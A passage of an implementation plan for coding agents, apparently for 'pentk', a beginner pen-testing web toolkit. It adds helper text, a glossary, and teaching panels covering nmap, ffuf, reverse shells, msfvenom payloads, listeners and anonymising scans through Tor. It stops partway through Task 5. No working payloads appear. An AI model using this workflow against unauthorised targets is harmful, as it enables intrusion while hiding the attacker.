# pentk Plan 4 Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Make every tab in pentk teach a beginner pen-tester while they use it — deeper "What does X do?" panels with a fixed 4-section structure, a new Glossary tab, and always-visible helper text under every form input.

**Architecture:** Pure content additions. Single file does most work (`src/pentk_web/static/index.html`). Tiny touches to `src/pentk_web/static/app.js` (egress-result label rename) and `src/pentk_runner/egress_check.py` (banner strings). Test work is limited to ~4 string-assertion updates.

**Tech Stack:** Vanilla HTML, Tailwind CSS via CDN, vanilla JS. No new dependencies. No new APIs. No DB migration.

**Branch:** `feat/plan-4-teaching-panels` (already exists, base = `feat/plan-3-polish` HEAD `afcc8a7`).

**Reference spec:** [`docs/superpowers/specs/2026-04-28-pentk-plan-4-teaching-panels.md`](../specs/2026-04-28-pentk-plan-4-teaching-panels.md). Reach for the spec for "Try this first" target catalog (~10 entries), helper text catalog (~20 entries), and glossary term definitions (16 entries) — copied into individual tasks below to avoid cross-document references during implementation.

---

## Task 1: Privado → Proxy display string sweep

**Files:**
- Modify: `src/pentk_runner/egress_check.py:22-27` (the `banner` method)
- Modify: `src/pentk_web/static/index.html` — every `<option value="privado">…</option>` (search for the 6 occurrences) and the Dashboard `<p>` description (line 41)
- Modify: `src/pentk_web/static/app.js:28-29` — the egress-result label "Privado IP" → "Proxy IP"
- Test: `tests/test_egress_check.py` (find via grep — exact filename may differ; could be `tests/test_egress_check.py` or `tests/runner/test_egress_check.py`)

- [ ] **Step 1: Find the egress check test file**

```bash
cd /home/kreature/projects/pentk
grep -rln 'EgressCheckResult\|"Privado tunnel\|"Privado OK\|"TUNNEL BROKEN' tests/
```

Expected: prints one or more test file paths. The relevant one tests `EgressCheckResult.banner()` strings.

- [ ] **Step 2: Update test assertions to expect new strings (RED)**

Open the test file from Step 1. Find any string assertions on the banner output. Replace:

| Old (current code) | New (target) |
|---|---|
| `"Privado tunnel unreachable. Scans set to \`privado\` egress will refuse to run."` | `"Proxy unreachable. Scans set to proxy egress will refuse to run."` |
| `"TUNNEL BROKEN — direct and Privado IPs match. Don't run scans until fixed."` | `"TUNNEL BROKEN — direct and proxy IPs match. Don't run scans until fixed."` |
| `"Privado OK. Target sees {self.privado_ip}, not your direct IP {self.direct_ip}."` (or assertions matching `Privado OK.`) | `"Proxy OK. Target sees {self.privado_ip}, not your direct IP {self.direct_ip}."` (or assertions matching `Proxy OK.`) |

Replace each occurrence of `Privado tunnel unreachable`, `direct and Privado IPs match`, `Privado OK`, `Privado IP` in the test file with the new wording above. Save.

- [ ] **Step 3: Run tests to confirm they fail (RED)**

```bash
cd /home/kreature/projects/pentk
source .venv/bin/activate
pytest tests/ -k egress -v 2>&1 | tail -20
```

Expected: 1+ FAILS with assertion errors comparing old strings to new strings. If 0 fails, the test file from Step 1 didn't actually have string assertions — re-grep with broader patterns and update. If passing, you didn't change the right strings.

- [ ] **Step 4: Update the banner() method in egress_check.py (GREEN)**

In `src/pentk_runner/egress_check.py`, find the `banner` method (currently lines 22-27):

```python
    def banner(self) -> str:
        if not self.privado_ok:
            return "Privado tunnel unreachable. Scans set to `privado` egress will refuse to run."
        if self.tunnel_leaks:
            return "TUNNEL BROKEN — direct and Privado IPs match. Don't run scans until fixed."
        return f"Privado OK. Target sees {self.privado_ip}, not your direct IP {self.direct_ip}."
```

Replace with:

```python
    def banner(self) -> str:
        if not self.privado_ok:
            return "Proxy unreachable. Scans set to proxy egress will refuse to run."
        if self.tunnel_leaks:
            return "TUNNEL BROKEN — direct and proxy IPs match. Don't run scans until fixed."
        return f"Proxy OK. Target sees {self.privado_ip}, not your direct IP {self.direct_ip}."
```

(The instance attribute `self.privado_ip` stays — it's an internal name, not a display string. Only renaming display strings.)

- [ ] **Step 5: Run tests to confirm pass (GREEN)**

```bash
pytest tests/ -k egress -v 2>&1 | tail -10
```

Expected: All egress-related tests PASS.

- [ ] **Step 6: Update `<option>` labels in index.html**

Run:

```bash
grep -n 'value="privado"' src/pentk_web/static/index.html
```

Expected: 6 lines, all of the form `<option value="privado" selected>Privado SOCKS5 (your IP hidden)</option>` or similar.

For EACH match, replace the visible label text. The pattern:

```html
<option value="privado" selected>Privado SOCKS5 (your IP hidden)</option>
<option value="privado" selected>Privado SOCKS5</option>
```

Becomes:

```html
<option value="privado" selected>Tor / SOCKS5 (your IP hidden)</option>
<option value="privado" selected>Tor / SOCKS5</option>
```

The `value="privado"` attribute stays (don't break the API field). Only the inner display text changes.

Confirm:

```bash
grep -c 'value="privado"' src/pentk_web/static/index.html
grep -c 'Tor / SOCKS5' src/pentk_web/static/index.html
```

Expected: both print `6` (or matching counts depending on how many forms exist).

- [ ] **Step 7: Update Dashboard description text in index.html**

In `src/pentk_web/static/index.html`, find the Dashboard pane's description paragraph (around line 41):

```html
      <p class="text-sm text-slate-600">Confirms whether your Privado tunnel is up and hiding your real IP. Run before any scan.</p>
```

Replace with:

```html
      <p class="text-sm text-slate-600">Confirms whether your proxy (Tor by default) is up and hiding your real IP. Run before any scan.</p>
```

(This text gets reworked into the deeper panel in Task 4. For now, just rename the placeholder paragraph.)

- [ ] **Step 8: Update egress-result label in app.js**

In `src/pentk_web/static/app.js`, find the egress-result rendering block (around lines 27-30):

```javascript
    <div class="font-medium mb-1">${escapeHtml(data.banner)}</div>
    <div class="text-sm">Direct IP: <span class="font-mono">${escapeHtml(data.direct_ip ?? "—")}</span></div>
    <div class="text-sm">Privado IP: <span class="font-mono">${escapeHtml(data.privado_ip ?? "—")}</span></div>
```

Replace the third line:

```javascript
    <div class="text-sm">Proxy IP: <span class="font-mono">${escapeHtml(data.privado_ip ?? "—")}</span></div>
```

(`data.privado_ip` is the API field — leave it alone. Only the visible label changes.)

- [ ] **Step 9: Verify the JS still parses**

```bash
node --check src/pentk_web/static/app.js
```

Expected: silent / exit 0.

- [ ] **Step 10: Run the full test suite**

```bash
pytest -q 2>&1 | tail -5
```

Expected: 396 passed, 1 skipped, 2 deselected (same as before this task — banner string tests now expect new strings).

- [ ] **Step 11: Commit**

```bash
git add src/pentk_runner/egress_check.py src/pentk_web/static/index.html src/pentk_web/static/app.js tests/
git commit -m "feat(web): rename Privado→Proxy in user-visible strings

API field name and DB column stay 'privado' (changing those is
breaking). Display-only sweep covers banners, form option labels,
egress-result row label, and Dashboard description. Test
assertions updated to match."
```

---

## Task 2: Field-level helper text spans

**Files:**
- Modify: `src/pentk_web/static/index.html` (~20 input fields across 10 tabs)

**Why:** Every input gets a `<span class="text-xs text-slate-500 block mt-0.5">…</span>` directly under it, inside the same `<label>`. The pattern already exists for the nmap target field — generalize it. Voice: ≤25 words per helper, imperative.

- [ ] **Step 1: Add helper text to Engagements form**

In `src/pentk_web/static/index.html`, find the `<form id="new-eng">` block. The current `<input name="name" required …>` has no helper. Add a sibling `<span>` directly after the input:

```html
      <form id="new-eng" class="flex gap-2">
        <input name="name" required placeholder="e.g. HTB-Lame" class="border rounded px-2 py-1 flex-1">
        <button class="bg-blue-600 text-white px-3 py-1 rounded">+ New</button>
      </form>
```

Becomes:

```html
      <form id="new-eng" class="space-y-1">
        <div class="flex gap-2">
          <input name="name" required placeholder="e.g. HTB-Lame" class="border rounded px-2 py-1 flex-1">
          <button class="bg-blue-600 text-white px-3 py-1 rounded">+ New</button>
        </div>
        <span class="text-xs text-slate-500 block mt-0.5">One target, box, or network. e.g. "HTB-Lame" or "client-acme-jan26".</span>
      </form>
```

- [ ] **Step 2: Add/update helper text in nmap form**

The nmap form already has helper text on the Target field (an existing `<span>`). Replace the existing helper and add new ones for Ports.

Find:

```html
          <span class="font-medium">Target (IP, hostname, or CIDR)</span>
          <input name="target" required placeholder="10.0.0.5" class="block border rounded px-2 py-1 w-full font-mono">
          <span class="text-xs text-slate-500">Tip: for own lab targets only. Toolkit will warn if target looks public.</span>
```

Replace with:

```html
          <span class="font-medium">Target (IP, hostname, or CIDR)</span>
          <input name="target" required placeholder="10.0.0.5" class="block border rounded px-2 py-1 w-full font-mono">
          <span class="text-xs text-slate-500 block mt-0.5">Single host or network range. Public targets only with permission. Use 127.0.0.1 to test against your own machine.</span>
```

Find the Ports input:

```html
          <span class="font-medium">Ports (optional)</span>
          <input name="ports" placeholder="leave blank for top 1000" class="block border rounded px-2 py-1 w-full font-mono">
        </label>
```

Replace with:

```html
          <span class="font-medium">Ports (optional)</span>
          <input name="ports" placeholder="leave blank for top 1000" class="block border rounded px-2 py-1 w-full font-mono">
          <span class="text-xs text-slate-500 block mt-0.5">Comma-separated (22,80,443) or range (1-1000). Blank = nmap's top 1000.</span>
        </label>
```

(Timing and Origin are select dropdowns — options self-describe, no helper.)

- [ ] **Step 3: Add helper text to ffuf form**

Find each ffuf input and add a helper span directly after each:

```html
          <span class="font-medium">Target URL (must contain FUZZ)</span>
          <input name="target_url" required placeholder="http://10.0.0.5/FUZZ" class="block border rounded px-2 py-1 w-full font-mono">
        </label>
```

Becomes (insert helper before `</label>`):

```html
          <span class="font-medium">Target URL (must contain FUZZ)</span>
          <input name="target_url" required placeholder="http://10.0.0.5/FUZZ" class="block border rounded px-2 py-1 w-full font-mono">
          <span class="text-xs text-slate-500 block mt-0.5">Full URL with FUZZ as the placeholder. ffuf swaps each wordlist entry into FUZZ.</span>
        </label>
```

Same pattern for Wordlist:

```html
          <span class="font-medium">Wordlist path</span>
          <input name="wordlist" required placeholder="/home/you/.pentk/wordlists/common.txt" class="block border rounded px-2 py-1 w-full font-mono">
          <span class="text-xs text-slate-500 block mt-0.5">Path to a .txt file, one entry per line. Try /snap/seclists/current/Discovery/Web-Content/common.txt.</span>
        </label>
```

Same pattern for Extensions:

```html
          <span class="font-medium">Extensions (optional, comma-separated)</span>
          <input name="extensions" placeholder="php,html,txt" class="block border rounded px-2 py-1 w-full font-mono">
          <span class="text-xs text-slate-500 block mt-0.5">Comma-separated, no dots. ffuf appends each to every wordlist entry.</span>
        </label>
```

(Origin select — no helper.)

- [ ] **Step 4: Add helper text to gobuster form**

```html
          <span class="font-medium">Target (URL for dir/vhost, bare domain for dns)</span>
          <input name="target" required placeholder="http://10.0.0.5/  or  example.com" class="block border rounded px-2 py-1 w-full font-mono">
          <span class="text-xs text-slate-500 block mt-0.5">URL for dir/vhost (with trailing /), bare domain for dns.</span>
        </label>
```

```html
          <span class="font-medium">Wordlist path</span>
          <input name="wordlist" required class="block border rounded px-2 py-1 w-full font-mono">
          <span class="text-xs text-slate-500 block mt-0.5">Same kind as ffuf — .txt, one per line.</span>
        </label>
```

```html
          <span class="font-medium">Extensions (dir mode only, optional)</span>
          <input name="extensions" placeholder="php,html" class="block border rounded px-2 py-1 w-full font-mono">
          <span class="text-xs text-slate-500 block mt-0.5">Only honored in dir mode. Comma-separated, no dots.</span>
        </label>
```

(Mode and Origin selects — no helpers.)

- [ ] **Step 5: Add helper text to whatweb form**

```html
          <span class="font-medium">Target URL</span>
          <input name="target_url" required placeholder="http://10.0.0.5" class="block border rounded px-2 py-1 w-full font-mono">
          <span class="text-xs text-slate-500 block mt-0.5">Full URL. whatweb checks one page at a time.</span>
        </label>
```

(Aggression and Origin selects — no helpers.)

- [ ] **Step 6: Add helper text to subfinder form**

```html
          <span class="font-medium">Domain (bare apex)</span>
          <input name="domain" required placeholder="example.com" class="block border rounded px-2 py-1 w-full font-mono">
          <span class="text-xs text-slate-500 block mt-0.5">Domain only — no http://, no path. e.g. "example.com".</span>
        </label>
```

- [ ] **Step 7: Add helper text to revshell form**

(Language select — no helper.)

```html
          <span class="font-medium">LHOST (your callback IP — auto-detected from Tailscale)</span>
          <input name="lhost" required placeholder="100.64.x.y" class="block border rounded px-2 py-1 w-full font-mono">
          <span class="text-xs text-slate-500 block mt-0.5">Your callback IP. Auto-filled from Tailscale. Use 127.0.0.1 for local-only testing.</span>
        </label>
```

```html
          <span class="font-medium">LPORT (your callback port)</span>
          <input name="lport" type="number" inputmode="numeric" pattern="[0-9]+" min="1" max="65535" value="4444" required class="block border rounded px-2 py-1 w-full font-mono">
          <span class="text-xs text-slate-500 block mt-0.5">Any 1024-65535 that's free. Listener and payload must use the same number.</span>
        </label>
```

- [ ] **Step 8: Add helper text to msfvenom form**

(Payload type select — no helper.)

```html
          <span class="font-medium">Output format</span>
          <select name="format" class="block border rounded px-2 py-1 w-full">
            <option value="elf" selected>elf</option>
            ...
          </select>
          <span class="text-xs text-slate-500 block mt-0.5">Match the platform of the target. elf for Linux, exe for Windows, php for web shells, raw for shellcode.</span>
        </label>
```

```html
          <span class="font-medium">LHOST</span>
          <input name="lhost" required placeholder="100.64.x.y" class="block border rounded px-2 py-1 w-full font-mono">
          <span class="text-xs text-slate-500 block mt-0.5">Same meaning as in revshell. Auto-filled from Tailscale.</span>
        </label>
```

```html
          <span class="font-medium">LPORT</span>
          <input name="lport" type="number" inputmode="numeric" pattern="[0-9]+" min="1" max="65535" value="4444" required class="block border rounded px-2 py-1 w-full font-mono">
          <span class="text-xs text-slate-500 block mt-0.5">Same meaning as in revshell. Must match your listener LPORT.</span>
        </label>
```

```html
          <span class="font-medium">Output filename (basename only)</span>
          <input name="out_filename" required placeholder="rev.elf" class="block border rounded px-2 py-1 w-full font-mono">
          <span class="text-xs text-slate-500 block mt-0.5">No path separators. Lands at ~/.pentk/payloads/&lt;engagement&gt;/&lt;filename&gt;.</span>
        </label>
```

- [ ] **Step 9: Add helper text to listener form**

```html
          <span class="font-medium">LPORT (must match the LPORT in your revshell/msfvenom payload)</span>
          <input name="lport" type="number" inputmode="numeric" pattern="[0-9]+" min="1" max="65535" value="4444" required class="block border rounded px-2 py-1 w-full font-mono">
          <span class="text-xs text-slate-500 block mt-0.5">Port the listener binds. Set this BEFORE running the payload. Match the LPORT in your revshell or msfvenom output.</span>
        </label>
```

- [ ] **Step 10: Verify**

```bash
grep -c 'class="text-xs text-slate-500 block mt-0.5"' src/pentk_web/static/index.html
```

Expected: at least 17 matches (1 engagements + 2 nmap + 3 ffuf + 3 gobuster + 1 whatweb + 1 subfinder + 2 revshell + 4 msfvenom + 1 listener = 18 helpers).

- [ ] **Step 11: Commit**

```bash
git add src/pentk_web/static/index.html
git commit -m "feat(web): always-visible helper text under every form input

Each input gets a small grey hint underneath explaining what the
field expects, why it matters, or where to look. Mobile-friendly
(no hover dependency, no extra taps). Replaces the existing one-off
nmap target hint with the new uniform pattern."
```

---

## Task 3: Glossary tab

**Files:**
- Modify: `src/pentk_web/static/index.html` — add new tab button + new `<section data-pane="glossary">` block

- [ ] **Step 1: Add the Glossary tab button**

In `src/pentk_web/static/index.html`, find the nav block (around line 24). Add a new button at the END of the nav (after the Listener button, before the closing `</nav>`):

```html
    <button data-tab="listener" class="tab-btn shrink-0 px-3 py-2 rounded font-medium">Listener</button>
    <button data-tab="glossary" class="tab-btn shrink-0 px-3 py-2 rounded font-medium">Glossary</button>
  </nav>
```

- [ ] **Step 2: Add the Glossary section**

In `src/pentk_web/static/index.html`, find the closing of the Listener pane (around line 329 — `</section>`). After it and BEFORE `</main>` (around line 331), insert:

```html
    <!-- Glossary -->
    <section data-pane="glossary" class="hidden space-y-4">
      <h2 class="text-xl font-semibold">Glossary</h2>

      <div class="bg-white border rounded p-3">
        <h3 class="font-semibold mb-2">Workflow at a glance</h3>
        <ol class="list-decimal list-inside space-y-1 text-sm">
          <li>Pick / define a target — <button class="text-blue-600 underline" onclick="showTab('engagements')">Engagements</button></li>
          <li>Confirm the proxy is up — <button class="text-blue-600 underline" onclick="showTab('dashboard')">Dashboard</button></li>
          <li>Discover scope (subdomains) — <button class="text-blue-600 underline" onclick="showTab('subfinder')">subfinder</button></li>
          <li>Map services on each host — <button class="text-blue-600 underline" onclick="showTab('scan')">nmap</button></li>
          <li>Fingerprint web apps — <button class="text-blue-600 underline" onclick="showTab('whatweb')">whatweb</button></li>
          <li>Find hidden web paths — <button class="text-blue-600 underline" onclick="showTab('ffuf')">ffuf</button> or <button class="text-blue-600 underline" onclick="showTab('gobuster')">gobuster</button></li>
          <li>Pick an exploit (research outside pentk)</li>
          <li>Generate a payload — <button class="text-blue-600 underline" onclick="showTab('revshell')">revshell</button> or <button class="text-blue-600 underline" onclick="showTab('msfvenom')">msfvenom</button></li>
          <li>Catch the callback — <button class="text-blue-600 underline" onclick="showTab('listener')">Listener</button></li>
        </ol>
      </div>

      <div class="bg-white border rounded p-3">
        <h3 class="font-semibold mb-2">Tools</h3>
        <table class="w-full text-sm">
          <thead class="text-left text-xs uppercase tracking-wide text-slate-500">
            <tr><th class="py-1">Tool</th><th class="py-1">Summary</th><th class="py-1 text-right">Open</th></tr>
          </thead>
          <tbody class="divide-y">
            <tr><td class="py-2 font-mono">nmap</td><td class="py-2">Sends a TCP connect attempt to each port on the target and reports which ones accepted the connection.</td><td class="py-2 text-right"><button class="text-blue-600 underline" onclick="showTab('scan')">→</button></td></tr>
            <tr><td class="py-2 font-mono">ffuf</td><td class="py-2">Brute-forces hidden web paths by trying every entry from a wordlist where you put the FUZZ placeholder in the URL.</td><td class="py-2 text-right"><button class="text-blue-600 underline" onclick="showTab('ffuf')">→</button></td></tr>
            <tr><td class="py-2 font-mono">gobuster</td><td class="py-2">Brute-forces hidden web paths, subdomains, or virtual hosts depending on mode. Similar to ffuf but separate output style.</td><td class="py-2 text-right"><button class="text-blue-600 underline" onclick="showTab('gobuster')">→</button></td></tr>
            <tr><td class="py-2 font-mono">whatweb</td><td class="py-2">Fingerprints a single web page — server, CMS, JS frameworks, plugins.</td><td class="py-2 text-right"><button class="text-blue-600 underline" onclick="showTab('whatweb')">→</button></td></tr>
            <tr><td class="py-2 font-mono">subfinder</td><td class="py-2">Finds subdomains of a target by querying public OSINT sources. Passive — never touches the target.</td><td class="py-2 text-right"><button class="text-blue-600 underline" onclick="showTab('subfinder')">→</button></td></tr>
            <tr><td class="py-2 font-mono">revshell</td><td class="py-2">Generates a one-liner that, pasted into a compromised target, makes the target connect back to your listener.</td><td class="py-2 text-right"><button class="text-blue-600 underline" onclick="showTab('revshell')">→</button></td></tr>
            <tr><td class="py-2 font-mono">msfvenom</td><td class="py-2">Builds a binary file (ELF/EXE/PHP/JSP/script) that, when run on a target, opens a reverse shell to your LHOST:LPORT.</td><td class="py-2 text-right"><button class="text-blue-600 underline" onclick="showTab('msfvenom')">→</button></td></tr>
            <tr><td class="py-2 font-mono">Listener</td><td class="py-2">Binds a TCP port and waits for a reverse shell to connect in, then gives you an interactive terminal in the browser.</td><td class="py-2 text-right"><button class="text-blue-600 underline" onclick="showTab('listener')">→</button></td></tr>
          </tbody>
        </table>
      </div>

      <div class="bg-white border rounded p-3">
        <h3 class="font-semibold mb-2">Concepts</h3>
        <dl class="space-y-3 text-sm">
          <div id="glossary-term-bind-shell"><dt class="font-medium">bind shell</dt><dd>Opposite of a reverse shell. Target opens a port and waits; attacker connects in. Rare in practice because most targets sit behind firewalls that block inbound — that's why we usually use reverse shells.</dd></div>
          <div id="glossary-term-egress"><dt class="font-medium">egress</dt><dd>The way a scan leaves your machine. <code>direct</code> means your real IP is visible. <code>privado</code> (the API value) means via a SOCKS5 proxy — Tor by default in pentk.</dd></div>
          <div id="glossary-term-engagement"><dt class="font-medium">engagement</dt><dd>A scoped piece of work. One target, one box, or one network. All scans, hosts, and findings belong to an engagement so you can keep separate jobs separate.</dd></div>
          <div id="glossary-term-lhost"><dt class="font-medium">LHOST</dt><dd>"Listening host." The IP your payload calls back to — i.e. your IP from the target's point of view. Auto-filled from Tailscale when available.</dd></div>
          <div id="glossary-term-lport"><dt class="font-medium">LPORT</dt><dd>"Listening port." The port your listener binds and the port your payload connects to. Must match between the listener and the payload.</dd></div>
          <div id="glossary-term-listener"><dt class="font-medium">listener</dt><dd>A program (in pentk's case <code>socat</code> plus a Unix-socket bridge) that binds a TCP port and waits for a reverse shell to connect in, then gives you an interactive terminal.</dd></div>
          <div id="glossary-term-payload"><dt class="font-medium">payload</dt><dd>A small program or script that, when run on the target, makes the target connect back to your listener. Generated by <code>msfvenom</code> or <code>revshell</code>.</dd></div>
          <div id="glossary-term-port"><dt class="font-medium">port</dt><dd>A numeric label (1–65535) on a TCP/IP service. nmap finds which ports on a host are open — i.e. have something listening.</dd></div>
          <div id="glossary-term-proxy"><dt class="font-medium">proxy</dt><dd>A relay between you and the target. pentk uses SOCKS5 proxies. Tor is one. Mullvad and IVPN are others. The <code>egress=privado</code> option routes scans through whatever proxy you have configured in <code>~/.pentk/config.toml</code>.</dd></div>
          <div id="glossary-term-recon"><dt class="font-medium">recon</dt><dd>"Reconnaissance." The pre-attack phase of finding out what's on the target — hosts, services, technologies, subdomains. nmap, ffuf, whatweb, subfinder all do recon.</dd></div>
          <div id="glossary-term-reverse-shell"><dt class="font-medium">reverse shell</dt><dd>A shell session where the target (the compromised box) connects out to you, instead of you connecting to the target. Useful because most targets sit behind firewalls that block inbound but allow outbound.</dd></div>
          <div id="glossary-term-scope"><dt class="font-medium">scope</dt><dd>What you're allowed to scan. Always confirm scope in writing before scanning anything you don't own. Scanning out of scope is illegal even in some CTFs.</dd></div>
          <div id="glossary-term-service"><dt class="font-medium">service</dt><dd>What a port is running. e.g. port 22 / SSH, port 80 / nginx 1.18.0. nmap's <code>-sV</code> flag (which pentk uses by default) tries to identify the service from how it talks.</dd></div>
          <div id="glossary-term-socks5"><dt class="font-medium">SOCKS5</dt><dd>A network proxy protocol. The toolkit talks SOCKS5 to whatever proxy you configure. <code>socks5://host:port</code> or <code>socks5://user:pass@host:port</code> if it requires auth.</dd></div>
          <div id="glossary-term-tor"><dt class="font-medium">Tor</dt><dd>A free anonymity network. Each request goes through 3 random Tor relays before hitting the target. pentk uses Tor's local SOCKS5 port (<code>127.0.0.1:9050</code>) by default. Slow for nmap, fine for HTTP.</dd></div>
          <div id="glossary-term-tor-exit-node"><dt class="font-medium">Tor exit node</dt><dd>The third and last hop in a Tor circuit. The exit node is what the target sees as your IP. Many sites block known Tor exits.</dd></div>
        </dl>
      </div>
    </section>
```

(Note the `data-pane="glossary"` matches the new tab button's `data-tab="glossary"` — the existing `showTab` function in app.js handles arbitrary panel names by toggling the `hidden` class on `[data-pane]` elements, so no JS changes needed.)

- [ ] **Step 3: Verify the glossary section renders**

```bash
grep -c 'data-pane="glossary"\|data-tab="glossary"\|glossary-term-' src/pentk_web/static/index.html
```

Expected: `data-pane="glossary"` 1 match, `data-tab="glossary"` 1 match, `glossary-term-` 16 matches (one per concept entry). Total ≥18.

- [ ] **Step 4: Manual sanity (in browser)**

Run start-pentk.bat. On phone or DevTools mobile mode at 390x844:
- Glossary tab is visible at the right of the nav (may need horizontal scroll)
- Tap Glossary → page shows Workflow / Tools / Concepts in three white cards
- Tap any "→" or workflow link → switches to that tab
- Verify all 16 concepts are listed alphabetically

(If anything is broken, fix before commit. If layout looks rough, that's content/style — don't refactor; just confirm content is intact.)

- [ ] **Step 5: Commit**

```bash
git add src/pentk_web/static/index.html
git commit -m "feat(web): glossary tab — workflow + tools index + 16 concepts

New 11th nav button labeled 'Glossary'. Pane has three white-card
sections: 8-step recon-to-callback workflow with tab-jump links,
tools index with summary + open-tab links, and an alphabetical
<dl> of 16 concept terms with anchor ids for cross-linking from
per-tab teaching panels in subsequent commits."
```

---

## Task 4: Dashboard + Engagements teaching panels

**Files:**
- Modify: `src/pentk_web/static/index.html` — Dashboard pane (around line 38) and Engagements pane (around line 47)

**Why:** Both panes currently have a one-line description but no teaching panel. Add a `<details>` panel with the 4-section structure to each.

### Voice rules (every panel)
- **What it does:** Plain, definitional, 1-2 sentences (~30 words). No analogies.
- **When to use it:** Mentor-ish, references prev/next tool from the workflow chain (~50 words).
- **Reading the output:** Conversational. Reference actual GUI elements (~80 words).
- **Try this first:** Imperative recipe. Local + Public option. ~5 lines.

### Cross-linking convention
When a panel mentions a glossary term for the first time, wrap the term in:
```html
<a class="text-blue-600 underline" href="#glossary-term-X" onclick="showTab('glossary')">term</a>
```
where `X` is the kebab-case id (e.g. `glossary-term-egress`, `glossary-term-tor`). Cross-link the FIRST occurrence per panel only — repeated mentions stay plain.

- [ ] **Step 1: Insert Dashboard panel**

In `src/pentk_web/static/index.html`, find the Dashboard section (around line 38-44):

```html
    <!-- Dashboard -->
    <section data-pane="dashboard" class="space-y-3">
      <h2 class="text-xl font-semibold">Egress check</h2>
      <p class="text-sm text-slate-600">Confirms whether your proxy (Tor by default) is up and hiding your real IP. Run before any scan.</p>
      <button id="check-egress" class="bg-blue-600 text-white px-3 py-2 rounded">Run check</button>
      <div id="egress-result" class="hidden mt-3 border rounded p-3 bg-white"></div>
    </section>
```

Replace with:

```html
    <!-- Dashboard -->
    <section data-pane="dashboard" class="space-y-3">
      <h2 class="text-xl font-semibold">Egress check</h2>

      <details class="bg-amber-50 border border-amber-200 rounded p-3 text-sm">
        <summary class="font-medium cursor-pointer py-2">What does this do?</summary>

        <h4 class="font-semibold mt-3 mb-1">What it does</h4>
        <p>Compares your direct public IP to your <a class="text-blue-600 underline" href="#glossary-term-proxy" onclick="showTab('glossary')">proxy</a> public IP. If they match (or the proxy is unreachable), pentk refuses to run any scan tagged for proxy egress.</p>

        <h4 class="font-semibold mt-3 mb-1">When to use it</h4>
        <p>Run this every time you start a session, and again after editing <code>~/.pentk/config.toml</code> or <code>.env</code>. If you skip it, a misconfigured proxy will silently leak your real IP through nmap, ffuf, etc.</p>

        <h4 class="font-semibold mt-3 mb-1">Reading the output</h4>
        <ul class="list-disc list-inside space-y-1">
          <li><strong>Green banner</strong> + two different IPs → proxy is healthy. Safe to run scans.</li>
          <li><strong>Red banner "Proxy unreachable"</strong> → proxy daemon (e.g. <a class="text-blue-600 underline" href="#glossary-term-tor" onclick="showTab('glossary')">Tor</a>) is not running, or the host/port in config.toml is wrong.</li>
          <li><strong>Red banner "TUNNEL BROKEN"</strong> → both IPs match. Tunnel exists but isn't actually hiding you. Stop and fix.</li>
        </ul>

        <h4 class="font-semibold mt-3 mb-1">Try this first</h4>
        <div class="space-y-2">
          <p><span class="font-medium">Local:</span> Just hit <em>Run check</em>. Tor SOCKS5 should be on <code>127.0.0.1:9050</code>. Expect a green banner with a Tor exit IP somewhere in Europe or North America.</p>
          <p><span class="font-medium">Next step once basics click:</span> <a href="https://app.hackthebox.com/starting-point" target="_blank" rel="noopener" class="text-blue-600 underline">HackTheBox Starting Point</a> — free tier, gives you a real lab target IP over their VPN.</p>
        </div>
      </details>

      <p class="text-sm text-slate-600">Confirms whether your proxy (Tor by default) is up and hiding your real IP. Run before any scan.</p>
      <button id="check-egress" class="bg-blue-600 text-white px-3 py-2 rounded">Run check</button>
      <div id="egress-result" class="hidden mt-3 border rounded p-3 bg-white"></div>
    </section>
```

- [ ] **Step 2: Insert Engagements panel**

Find the Engagements section (around line 47-55):

```html
    <!-- Engagements -->
    <section data-pane="engagements" class="hidden space-y-3">
      <h2 class="text-xl font-semibold">Engagements</h2>
      <p class="text-sm text-slate-600">An <em>engagement</em> is a project folder for one target box, network, or lab. Each scan and host belongs to an engagement.</p>
      <form id="new-eng" class="space-y-1">
        ...
```

Replace the `<p>` with a panel before it:

```html
    <!-- Engagements -->
    <section data-pane="engagements" class="hidden space-y-3">
      <h2 class="text-xl font-semibold">Engagements</h2>

      <details class="bg-amber-50 border border-amber-200 rounded p-3 text-sm">
        <summary class="font-medium cursor-pointer py-2">What is an engagement?</summary>

        <h4 class="font-semibold mt-3 mb-1">What it does</h4>
        <p>An <a class="text-blue-600 underline" href="#glossary-term-engagement" onclick="showTab('glossary')">engagement</a> is the scope container for one piece of work — one target, one box, or one network. Every scan, host, finding, and payload is filed under an engagement so you can keep separate jobs separate.</p>

        <h4 class="font-semibold mt-3 mb-1">When to use it</h4>
        <p>Create an engagement before you run anything else. Without an active engagement selected in the header dropdown, every Run button stays disabled. Make a new engagement for each box, lab, or client job — never share an engagement across two unrelated targets.</p>

        <h4 class="font-semibold mt-3 mb-1">Reading the output</h4>
        <ul class="list-disc list-inside space-y-1">
          <li>The list below shows every engagement you've created, with creation timestamp.</li>
          <li>The header dropdown shows the same names — pick one to make it active. The pick persists across page reloads.</li>
          <li>Engagements have no delete button by design; cleanup is manual via the database. <a class="text-blue-600 underline" href="#glossary-term-scope" onclick="showTab('glossary')">Scope</a> matters — a long-running list is a feature, not clutter.</li>
        </ul>

        <h4 class="font-semibold mt-3 mb-1">Try this first</h4>
        <div class="space-y-2">
          <p><span class="font-medium">Local:</span> Type <code>lab-1</code> in the box and tap <em>+ New</em>. Should appear in the list and auto-fill the header dropdown.</p>
        </div>
      </details>

      <p class="text-sm text-slate-600">An <em>engagement</em> is a project folder for one target box, network, or lab. Each scan and host belongs to an engagement.</p>
      <form id="new-eng" class="space-y-1">
        ...
```

(Keep the existing `<p>` and `<form>` and `<ul>` after the new `<details>`.)

- [ ] **Step 3: Verify**

```bash
grep -c '<details class="bg-amber-50 border border-amber-200 rounded p-3 text-sm">' src/pentk_web/static/index.html
```

Expected: 10 matches (8 existing tool panels still have shallow versions + 2 new from this task).

```bash
grep -c '<h4 class="font-semibold mt-3 mb-1">What it does</h4>' src/pentk_web/static/index.html
```

Expected: 2 matches (this task's two new panels).

- [ ] **Step 4: Commit**

```bash
git add src/pentk_web/static/index.html
git commit -m "feat(web): teaching panels for Dashboard and Engagements

Both panes get a 4-section <details> panel: What it does, When to
use it, Reading the output, Try this first. References glossary
anchors for proxy, Tor, engagement, scope on first occurrence."
```

---

## Task 5: nmap, ffuf, gobuster teaching panels

**Files:**
- Modify: `src/pentk_web/static/index.html` — replace existing shallow `<details>` in three tool panes with the 4-section structure.

Same voice rules and cross-linking convention as Task 4.

- [ ] **Step 1: Replace nmap panel**

